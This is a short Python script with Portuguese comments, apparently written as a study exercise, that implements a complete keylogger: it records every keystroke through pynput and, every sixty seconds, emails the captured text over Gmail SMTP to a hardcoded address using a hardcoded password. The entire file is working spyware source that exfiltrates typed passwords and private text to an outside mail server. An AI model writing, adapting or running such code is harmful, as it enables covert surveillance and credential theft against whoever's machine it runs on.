from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""  # Variável global para armazenar o log de teclas

# Configurações do email
EMAIL_ORIGEM = 'estudo.keylogger@gmail.com'
EMAIL_DESTINO = 'estudo.keylogger@gmail.com'
SENHA_EMAIL = '96364317'  # Substitua pela senha do email

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Dados capturados pelo Keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email", e)

        log = ""  # Limpa o log após enviar o email

    # Agendar o envio do próximo email em 60 segundos (1 minuto)
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
    # se for uma tecla "normal"(letra, número, simbolo)
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<] "
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            pass # Ignorar control, shift, alt, etc...


# Iniciar o Keylogger e o envio automático para o email
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio automático de emails
    listener.join()